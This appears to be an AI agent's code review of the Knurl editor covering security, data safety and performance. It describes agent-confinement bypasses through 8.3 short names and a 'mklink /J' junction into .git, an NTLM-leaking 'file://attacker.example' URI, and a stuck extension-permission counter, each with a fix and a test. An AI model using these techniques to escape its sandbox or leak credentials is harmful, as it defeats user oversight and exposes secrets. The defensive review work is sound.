# Claude (independent agent): security, data safety and performance review, commit `85b916b`

Reviewer: **Claude (independent agent)**. Commit: `85b916b`. Read only; I did not read the other files in `review/inbox/`.

**Note on the working tree:** while I worked, the tree had changes nobody had committed yet in `fileops/src/confined.rs`, `apply_edit.rs`, `custom_editors.rs`, `extension_host.rs`, `pages/src/windows.rs` and `settings/src/jsonc.rs`. All findings are against `85b916b`. Where an uncommitted change touches a finding, the finding says so.

**What I did:** I read the code paths end to end, including the layer above and the tests next to them. I ran no cargo commands. I ran three small experiments outside the repository, in a scratch folder:
- `dir /x` on a folder with `.git` and `.knurl`, to check 8.3 short names.
- Node.js 22.23.4 with `--permission`, to test junction creation and other APIs.
- The real `limits.mjs` preload against a local TCP listener, to test the network block.

**Covered:** agent confinement (`confined.rs`, `agent_files.rs`, `may_edit_freely`); the extension boundary (`extension_host.rs`, `language_servers/host.rs`, `requests.rs` applyEdit, `custom_editors.rs` save, `main.cjs`/`tasks.cjs`, `programs.rs` Node flags, `limits.mjs`); `pages` (`site.rs`, `limits.rs`, the activation mark); `.vsix` unpacking (`package.rs`); `git/copies.rs`; saving (`text/document.rs`, `editor/buffer.rs`, `editor.rs`); sessions and backups (`session/lib.rs`, `backup.rs`, `auto_save.rs`); `agent/policy.rs`; Claude Code permission decoding; hot paths in `editor/element.rs` prepaint, `syntax` (`lexical.rs`) and `file_tree.rs`.

**Not covered:** `crates/sandbox`, `plugin-host`, `dap`/debugger, `terminal`, `search`, `acp` connection internals, `pages/windows.rs` beyond the mark logic, `page.js` beyond activation, and the shared-task file.

---

### 1. Agents can write into `.git` / `.knurl` through 8.3 short names or links inside the folder

- **Kind:** security
- **Severity:** high
- **Where:**
  - `crates/fileops/src/confined.rs:66-87` (`Confined::resolve_for_write`)
  - `crates/workbench/src/agent_panel.rs:2636` (`may_edit_freely`)
- **What happens:**
  - `resolve_for_write` checks the `PROTECTED` names (`.git`, `.knurl`, …) only on the path *as spelled*.
  - `resolve` then follows the path on disk and only checks that the result is inside the root.
  - So `GIT~1/hooks/pre-commit` passes both checks: Windows resolves it to `<root>\.git\hooks\pre-commit`, which is inside the root, and `GIT~1` is not a protected name. The same holds for `KNURL~1/...`.
  - So does any in-folder junction or link that points into `.git`. For example, a sandboxed agent command runs `mklink /J x .git`. Junctions need no privilege, and the sandbox may write in the project. The file tool, which runs as the user, then writes `x/hooks/pre-commit`.
  - Writes go through `write_atomically`. It follows the link too (`file_behind` canonicalizes), so the real `.git` file is replaced.
- **Why it matters:** writing `.git/hooks/*` or `.git/config` (`core.fsmonitor`, `core.hooksPath`) runs code as the user the next time they use git. Writing `.knurl/` changes agent policy. Both are exactly what the protected list exists to stop. This affects:
  - ACP `fs/write_text_file` (`agent_files.rs:133`)
  - Knurl's own agent write and edit tools (`agent/src/tools/files.rs:527-665`)
  - extension edits (`language_servers/host.rs:582`)
  - the save path of custom editors in the working tree
- **Second problem, in `may_edit_freely`:** it decides whether an agent in a copy may edit *without asking*. It rejects hidden names by checking `rules.display(&path)`, the lexical path. So `VSCODE~1/tasks.json` and `GITHUB~1/workflows/x.yml` are approved silently. Those changes then reach the user's project when they bring the copy in.
- **Evidence:**
  - `dir /x` in a fresh folder on this machine listed `GIT~1 .git` and `KNURL~1 .knurl`, and `ls GIT~1` showed `hooks`.
  - I followed `resolve` → `check_inside` → `check_new_path`: the nearest existing folder `GIT~1\hooks` canonicalizes to `\\?\…\.git\hooks`, which starts with the canonical root.
  - The tests in `confined.rs` cover neither 8.3 names nor links into protected folders.
  - The **uncommitted** working-tree change (`real_relative` + `is_protected` on the resolved path) fixes `resolve_for_write` for both cases. `may_edit_freely` still checks the spelled path.
- **Suggested fix:**
  - Keep the working-tree change in `resolve_for_write`.
  - In `may_edit_freely`, apply the dot-name check to the resolved relative path (the same `real_relative`) instead of `display(&path)`.
  - Also consider refusing any name component that contains `~` followed by a digit, before touching the disk. Then a short name can never be one spelling of two files.
- **Test:**
  - `resolve_for_write("GIT~1/hooks/pre-commit")` and `"KNURL~1/x"` fail. On Windows, create the folder, check with `GetShortPathNameW` that a short name exists, and skip the test if 8.3 names are off.
  - `may_edit_freely(rules, "VSCODE~1/tasks.json")` is false.

### 2. The host-wide "acting" counter can stay on forever: dropped and unanswered requests never give it back

- **Kind:** security
- **Severity:** high
- **Where:**
  - `crates/workbench/src/language_servers/host.rs:1282-1322` (`ask_host`)
  - `host.rs:1197-1214` (`extension_tasks`, 20 s timer)
  - `web_pages.rs:177` (`page_said`)
  - `main.cjs:523` (`knurl/run`, no time limit)
- **What happens:**
  - `ask_host` does `server.acting += 1` and gives the count back only after `request.await` returns, *inside the same spawned future*.
  - If the returned `Task` is dropped, the future is cancelled and the count is never given back:
    - `extension_tasks` drops every host's `ask_host` task when `TASKS_PATIENCE` (20 s) runs out (`select(all, timer)`).
    - `host.wake()` in `tasks.cjs` waits for extension activation without `patiently`, so even a *benign* slow activation or provider can leave the count stuck.
  - If the host never answers, the count stays as well:
    - `knurl/run`, `knurl/clickStatus` and `knurl/pageSaid` have no time limit on either side.
    - A command handler that never settles, `await new Promise(() => {})`, keeps `acting > 0` for the life of the host.
  - `acting` belongs to the host, not to one extension. While it is above zero, *every* limited extension in that host gets `acting = true` on every request:
    - Workspace edits that create, delete or rename any file in the project (`may_change`, `acting` branch) and edit files that are not open.
    - `Ask::Copy` (clipboard write), `Ask::Save` and `SaveAll`, opening files, `ShowView`.
    - Modal messages, focusing terminals and output.
    - In the working tree, also the new `writes_files` save gate, which relies on `trusted_now`.
- **Why it matters:** the rule that a limited extension acts only while the user waits on it (ADR-032) can be beaten for good with one user action. That action can be opening "Run Task" or clicking any extension's command or status item. After it, a malicious or merely slow extension can delete, rename or rewrite project files with no user present. Rewriting `package.json` scripts, `.vscode/tasks.json` or `Makefile` leads to code execution later.
- **Evidence:** I read the code; I did not run it. In `ask_host` the decrement sits after `request.await` in a `cx.spawn` future. GPUI cancels a dropped `Task`. `extension_tasks` drops the inner tasks on timeout. Nothing on the Rust side limits how long a request may take (`jsonrpc::Client::request_raw` has no timeout).
- **Suggested fix:**
  - Hold the increment in an RAII guard that decrements in `Drop`, so cancellation gives it back.
  - Put a hard limit on how long one request can count as acting, for example 30 s from the user's action, even while the request is still running. Prefer a deadline (`acting_until: Instant`) over a counter.
  - The extension identity in asks is self-reported, so `acting` cannot be made per-extension inside one Node process. Say so in the ADR, and show while a host is "acting" (for example a status-bar spinner naming the command).
- **Test:**
  - Unit test: an `ask_host` whose task is dropped leaves `acting == 0`.
  - Integration test with the test extension: a command that never resolves; after the deadline, an `applyEdit` deleting a file is refused.

### 3. Extension-supplied `file://host/...` URIs are resolved on disk before any check: NTLM leak, network egress, UI freeze

- **Kind:** security
- **Severity:** high
- **Where:**
  - `crates/workbench/src/workspace/extension_host.rs:1045` (`open_for_extension`, from `Ask::Open` and `Ask::OpenLink`)
  - `extension_host.rs:1020` (`told_editor`, from `Ask::Select`, `Ask::Reveal`, `Ask::Snippet`)
  - `crates/lsp/src/uri.rs:72-80` (`to_path` turns a host into `\\host\share`)
- **What happens:**
  - A limited extension sends `knurl/open` with `file://attacker.example/share/x`, or calls `vscode.window.showTextDocument` with such a URI.
  - `uri::to_path` returns `\\attacker.example\share\x`.
  - `open_for_extension` calls `text::normalize_path`, which is `fs::canonicalize`, **before** the `Access::Limited && !(acting && inside)` refusal.
  - `told_editor` does the same for Select, Reveal and Snippet, with no access check at all.
  - Windows then opens an SMB connection to that host (and a WebDAV/HTTP fallback where the WebClient service runs), as the user, offering NTLM credentials. All of this happens on the UI thread.
- **Why it matters:**
  - The user's NTLMv2 hash and user name go to a computer the extension chose, with no user action.
  - A limited extension has "no network" (its own Node process is blocked), but this gets it network access through the editor.
  - Each request freezes the editor for the SMB timeout, which can be many seconds.
  - `pages/src/site.rs` (`Roots::find`) already guards against exactly this ("A path outside is not even looked at: on Windows that alone can send the user's name to another computer"). The host bridge doesn't.
- **Evidence:** I followed `Ask::Open` → `uri::to_path` → `open_for_extension` → `normalize_path` → `canonicalize`. I did not run it. The uncommitted working-tree changes to `extension_host.rs` don't touch this.
- **Suggested fix:**
  - For URIs from extensions (and from language servers), refuse non-local paths (UNC, `\\?\UNC\`, `\\.\`, `\\?\GLOBALROOT`) before any disk access.
  - Do the lexical check (absolute, no `..`, starts with the root) first, as `pages/site.rs` does.
  - Move the `normalize_path` in `told_editor` and `open_for_extension` off the UI thread, or look editors up by the lexical path first.
- **Test:** `open_for_extension` and `told_editor` with `file://example.invalid/share/a.txt` must refuse without calling the file system. A test hook that counts `canonicalize` calls, or a `to_path` variant `to_local_path` that returns `None` for hosts, makes this testable.

### 4. Saving by hand blocks the UI thread: encode, write, fsync, rename retries, and waiting on a background save's lock

- **Kind:** performance
- **Severity:** medium
- **Where:**
  - `crates/editor/src/editor.rs:3165` (`write_to`)
  - `crates/editor/src/buffer.rs:973` (`Buffer::save_to`) and `buffer.rs:998` (`stop_background_save`)
  - `crates/text/src/document.rs:224` (`Document::save_to`) and `:398` (`write_atomically`)
  - Also `editor.rs:494` (`check_disk`, on every tab or window activation)
- **What happens:**
  - Ctrl+S, `save_if_dirty`, Save All and the agent's in-editor write (`agent_files.rs`, which calls `save_if_dirty`) all run `Document::save_to` synchronously on the UI thread.
  - That means `rope.to_string()` (a full copy), encoding (a second copy for CRLF or other encodings), `write_all`, `sync_all` (FlushFileBuffers), then `rename_over`. The rename sleeps 5+10+20+40+80 ms on the UI thread while Defender or the indexer holds the file.
  - Before that, `settle_writes`/`stop_background_save` lock the `writes` mutex. A running auto-save holds that mutex for its whole write and fsync (`buffer.rs:1041-1052`), so the UI thread also waits for the *other* save's fsync.
  - `check_disk` takes the same lock, plus a `metadata` call, whenever a tab is activated. With `files.autoSave: onFocusChange/onWindowChange`, switching away and back often lands while the auto-save is still flushing.
- **Why it matters:** CLAUDE.md §1 says to never block the UI thread. On Windows, fsync plus the Defender scan of a new file routinely takes tens of ms, and a 50–200 MB file takes hundreds of ms. The editor stutters on every Ctrl+S, which users notice.
- **Evidence:** I followed the code (cited above). I did not measure.
- **How to measure:** open a 100 MB file, type, press Ctrl+S, and log the frame time in `Window::draw`. Or wrap `write_to` in an `Instant` and log anything above 8 ms.
- **Suggested fix:**
  - Run the hand save the same way as `save_in_background`: snapshot the `Document` (an O(1) rope clone), write on the background executor, and apply `saved`/`disk_state`/messages when it finishes.
  - Keep the "changed on disk, save again to overwrite" check before starting.
  - Do not lock `writes` on the UI thread. Use `try_lock`, or have the background side post its result.
  - For callers that need to know the save finished (agent write, close-after-save), return a `Task`.
- **Test:** a test with a fake slow writer (a writer trait in `text` behind a test seam) that checks the UI-side call returns before the write ends and that the buffer becomes clean after it.

### 5. Extension `applyEdit` checks every path on disk on the UI thread (up to 2,000 files)

- **Kind:** performance
- **Severity:** medium
- **Where:** `crates/workbench/src/language_servers/requests.rs:601` → `host.rs:1639` (`host_edit_refused`) → `host.rs:577` (`may_change`)
- **What happens:**
  - For every `workspace/applyEdit` from a limited host, `may_change` runs `Confined::new(root)` (canonicalize) and then `resolve_for_write` for every step.
  - Each `resolve_for_write` call costs `symlink_metadata` + `canonicalize`, or `check_new_path`'s walk. With the working-tree fix, `real_relative` adds one more canonicalize.
  - All of this runs synchronously inside the `LanguageServers` entity, on the UI thread.
  - `lsp::edits` allows `MAX_FILES = 2_000`.
- **Why it matters:** a rename across 500–2,000 files (or an extension that formats or edits on every change) does 1,000–6,000 file-system calls on the UI thread. On Windows with Defender that is typically 50–500 ms of freeze. `apply_edit.rs` already prepares the plan on a background thread and checks paths again there.
- **Evidence:** I read the code; I did not measure. The measurement is to time `host_edit_refused` with a 2,000-file `WorkspaceEdit` from the test extension.
- **Suggested fix:** do only the cheap checks synchronously (the `acting`/open-file rule, absolute paths, no `..`). Move the `Confined` checks into `apply_workspace_edit`'s background `prepare` step, passing it a "limited host" flag, so they run once with the other disk work.
- **Test:** a unit test that `may_change` gets the same answers when called from the prepare step. Also a benchmark in `bench/` for a 2,000-file edit.

### 6. File tree: every reload clones all visible rows, and folders have no size cap

- **Kind:** performance
- **Severity:** low
- **Where:** `crates/workbench/src/file_tree.rs:331-382` (`rebuild_rows` / `push_children`), `:168` (`read_dir`)
- **What happens:**
  - Every folder load (each watcher batch that touches a shown folder, each expand or collapse) rebuilds `rows` from scratch.
  - The rebuild clones every visible `Entry` (a `PathBuf` allocation plus a `SharedString`).
  - `read_dir` has no cap on entries. Expanding `node_modules` or `target/debug/deps` (tens of thousands of entries) makes each rebuild O(visible rows) allocations on the UI thread.
  - The watcher fires about every 120 ms during a build that writes into an expanded folder.
- **Why it matters:** the guide's "file tree with 100,000 files" target. Rendering is virtualized, but the row model is not.
- **Suggested fix:**
  - Store rows as `(Arc<Entry>, depth)` or as indices into `children`, so a rebuild is cheap.
  - Rebuild only the subtree of the folder that changed.
  - Cap entries per folder (for example 10,000, with a "N more…" row).
- **Test:** a benchmark of `rebuild_rows` with a 50,000-entry expanded folder.

### 7. Lexical highlighting: an edit near the top makes the next paint rescan up to 4 MB, in paint

- **Kind:** performance
- **Severity:** low
- **Where:** `crates/syntax/src/lexical.rs:443-490` (`highlights`, called from `editor/src/element.rs:1011` in `prepaint`); `lib.rs:167` (`invalidate`)
- **What happens:**
  - Line states are forgotten from the edited line onwards. The next `highlights` call for a range far below then scans every line from the edit to the view, synchronously inside `prepaint`.
  - The module doc accepts this for the *first* look at the end of a file. But with the same file in two panes (typing at the top, the other pane at the bottom), it happens on **every keystroke**, for files up to `MAX_BYTES` = 4 MB.
- **Why it matters:** a per-keystroke O(file) cost on the UI thread for languages without a tree-sitter grammar.
- **Evidence:** I read the code; I did not measure. I am unsure how common split views of one large file are.
- **Suggested fix:**
  - Cap the catch-up work per frame (for example 20k lines). Draw lines whose state is not known yet uncolored, then catch up on a background task or over the next frames.
  - Alternatively, store checkpoints every N lines and stop early when a recomputed state equals the old one: the usual "state converged" trick, which keeps an edit from invalidating everything below.
- **Test:** edit line 1 of a 100k-line lexical file and check that `highlights` for the last screen scans at most a bounded number of lines.

### 8. Restoring backups drops unsaved encoding or line-ending changes when the text matches the file

- **Kind:** data-safety
- **Severity:** low
- **Where:** `crates/session/src/lib.rs:477` (`is_on_disk`), used in `read_backups` at `:207`
- **What happens:**
  - On restore, a backup is deleted as "saved after all" when the file's decoded rope equals the backup's rope.
  - The format is not compared: encoding, BOM, CRLF.
  - So a user who changed only the encoding or line endings (`set_format`, which makes the document dirty) and then crashed loses that change silently: the backup is removed and the tab opens clean.
- **Why it matters:** a small, silent data loss. The user believes the conversion is pending.
- **Suggested fix:** also compare `doc.format()` with the reopened document's `format()` (and `bom`) before treating the backup as saved.
- **Test:** in `session/src/tests.rs`, back up a document whose text equals the file but with `crlf` flipped; after `open`, the backup must still be restored.

### 9. Limited extensions in one host can read each other's secrets

- **Kind:** security
- **Severity:** low
- **Where:** `crates/workbench/src/language_servers/host.rs:1614-1624` (the `known` check), `extension_host.rs:970-995` (`Ask::Secret`)
- **What happens:**
  - The `extension` id in a `knurl/secret` request is written by the host process. All limited extensions share that process.
  - The only check is `program.has(extension)`, which is true for *any* extension in that host.
  - So extension B can `get` the stored tokens of extension A, including while A is not activated.
- **Why it matters:** the storage is namespaced by limited or full access, but not between extensions in one host. A malicious limited extension reads GitHub or cloud tokens that other extensions keep in `context.secrets`. This is inherent to one shared Node process, but users would expect per-extension secrets.
- **Suggested fix:** document it in ADR-032 and SECURITY_MODEL. Optionally run extensions that use `secrets` in a host of their own, or ask once per (requesting extension, owner) pair when a key is first read by a host that holds more than one extension.
- **Test:** none possible within one host. Add a doc test or ADR note.

### 10. Claude Code "Allow for this session" grants rules the user is not shown

- **Kind:** security / quality
- **Severity:** low (unsure)
- **Where:** `crates/claude_code/src/decode.rs:611-640`
- **What happens:**
  - The suggestions from Claude Code are passed back as they are, only narrowed to `destination: "session"`.
  - These are `permission_suggestions`: `addRules` such as `Bash(npm:*)`, `setMode: acceptEdits`, `addDirectories`.
  - The button only reads "Allow for this session" (or "…and accept edits"). It does not say which rule or folder is granted, so one click on a narrow-looking prompt can allow a whole family of commands or a new directory for the session.
- **Why it matters:** UI honesty around permissions (guide §8.6). The user can't see what they approve.
- **Evidence:** I read the decode path only. I did not check whether `render.rs` lists the suggestions elsewhere, hence "unsure".
- **Suggested fix:** render each suggestion in plain words under the prompt ("allows `npm …` commands", "adds folder X"). Drop `addDirectories` outside the project, and refuse any `setMode` other than `acceptEdits`.
- **Test:** a decode test where a suggestion of mode `bypassPermissions` or a directory outside the root is dropped.

---

## Checked and found clean (as far as I looked)

- **`limits.mjs` network block** (Node 22.23.4, `--permission`, real preload):
  - These fail with ENETUNREACH or ACCESS_DENIED: `fetch`, `http.get`, `tls.connect`, `WebSocket`, `http2.connect`, `process.binding`, `inspector.open`, `worker_threads`, `child_process`, WASI.
  - `fs.symlink`/junction creation fails ("fs.symlink API requires full fs.read and fs.write permissions"), so the writable storage folder can't become a way into the project or out of it.
  - On Node versions near the 22.13 minimum, the symlink rule may differ (untested). Consider raising the minimum to a version that enforces it.
- **`.vsix` unpacking** (`package.rs`): the size read is what counts, there are per-file, total and count limits, `..`, device names, streams and trailing dots are refused, symlink entries are refused, and `create_new` stops case-collision merging.
- **`pages/site.rs`:** files outside the roots are not even looked at (no UNC lookups), links are followed and checked again on the real path, and verbatim `..` can't pass because the canonical check is decisive. The rate limits in `limits.rs` are bounded.
- **`git/copies.rs`:**
  - `check()` canonicalizes the copy's git dir and requires its parent to be `<common>/worktrees`.
  - Merges and commits use `--no-verify`, and diffs use `--no-ext-diff --no-textconv`.
  - Removal deletes by our code without following links, and only for listed copies.
  - A small window remains between `check` and the git call, only reachable if an agent process outlives its turn.
- **Atomic save** (`write_atomically`): a temp file beside the target with `create_new`, fsync, rename with retry, the temp file removed on error, read-only refused, lossy save refused.
- **Session and backup files:** size-capped before parsing, damaged backups renamed and reported, writes to a temp file then rename.
- **`agent/policy.rs`:** read is always allowed; writes and executes are asked unless granted; execute grants are exact-call only; Ask mode denies.
- **`extension_host.rs`:**
  - The command allow-list blocks clipboard and running programs.
  - `command:` link arguments are only for the extension's own commands, and are bounded.
  - Settings writes are limited to declared keys and outside editor and server sections.
  - Terminals that run programs need full access.
